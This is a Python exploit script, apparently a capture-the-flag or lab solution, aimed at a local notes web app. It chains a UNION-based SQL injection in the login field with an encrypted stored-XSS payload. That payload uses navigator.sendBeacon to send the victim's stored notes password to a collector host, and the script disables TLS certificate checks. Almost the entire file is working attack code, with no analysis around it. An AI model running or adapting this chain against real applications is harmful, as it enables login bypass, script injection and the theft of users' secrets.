#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import hashlib
import os
import re
import ssl
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

from cryptography.hazmat.primitives.ciphers.aead import AESGCM


def b64(raw: bytes) -> str:
    return base64.b64encode(raw).decode()


def form(data: dict[str, str]) -> bytes:
    return urllib.parse.urlencode(data).encode()


def derive_key(username: str, password: str) -> bytes:
    salt = ("varnished-notes:v1:" + username).encode()
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 200000, 32)


def seal_for_note(key: bytes, plaintext: str) -> tuple[str, str]:
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(nonce, plaintext.encode(), None)
    return b64(nonce), b64(ct)


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.cj = CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cj),
            urllib.request.HTTPSHandler(context=ssl._create_unverified_context()),
        )

    def post(self, path: str, data: dict[str, str]) -> str:
        req = urllib.request.Request(
            self.base + path,
            data=form(data),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            method="POST",
        )
        with self.opener.open(req, timeout=10) as r:
            return r.read().decode("utf-8", "replace")

    def get(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=10) as r:
            return r.read().decode("utf-8", "replace")

    def cookie_header(self) -> str:
        return "; ".join(f"{c.name}={c.value}" for c in self.cj)


def sqli_login(base: str, xss_html: str, password: str) -> tuple[str, str]:
    key = derive_key("ignored", password)
    nonce_b64, ct_b64 = seal_for_note(key, xss_html)
    inj = (
        b"\xa1' UNION SELECT 0x"
        + nonce_b64.encode().hex().encode()
        + b",0x"
        + ct_b64.encode().hex().encode()
        + b" -- "
    )
    c = Client(base)
    c.post("/login", {"username": b64(inj), "key": key.hex()})
    page = c.get("/note")
    return c.cookie_header(), page


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://127.0.0.1:33173")
    ap.add_argument("--collector", default="//127.0.0.1:33912/leak/")
    ap.add_argument("--nonce", default=os.urandom(4).hex())
    args = ap.parse_args()

    password = "apw_" + args.nonce
    xss = (
        "<img src=x onerror=\"navigator.sendBeacon('"
        + args.collector.rstrip("/")
        + "/'+encodeURIComponent(localStorage.notes_password||''))\">"
    )
    cookie, page = sqli_login(args.base, xss, password)
    print(f"nonce={args.nonce}")
    print(f"cookie={cookie}")
    print(f"xss_len={len(xss)}")
    print(f"page_len={len(page)}")
    print(f"raw_img_present={'<img src=x onerror=' in page}")
    m = re.search(r"note-view.*", page)
    if m:
        print(m.group(0)[:500])


if __name__ == "__main__":
    main()
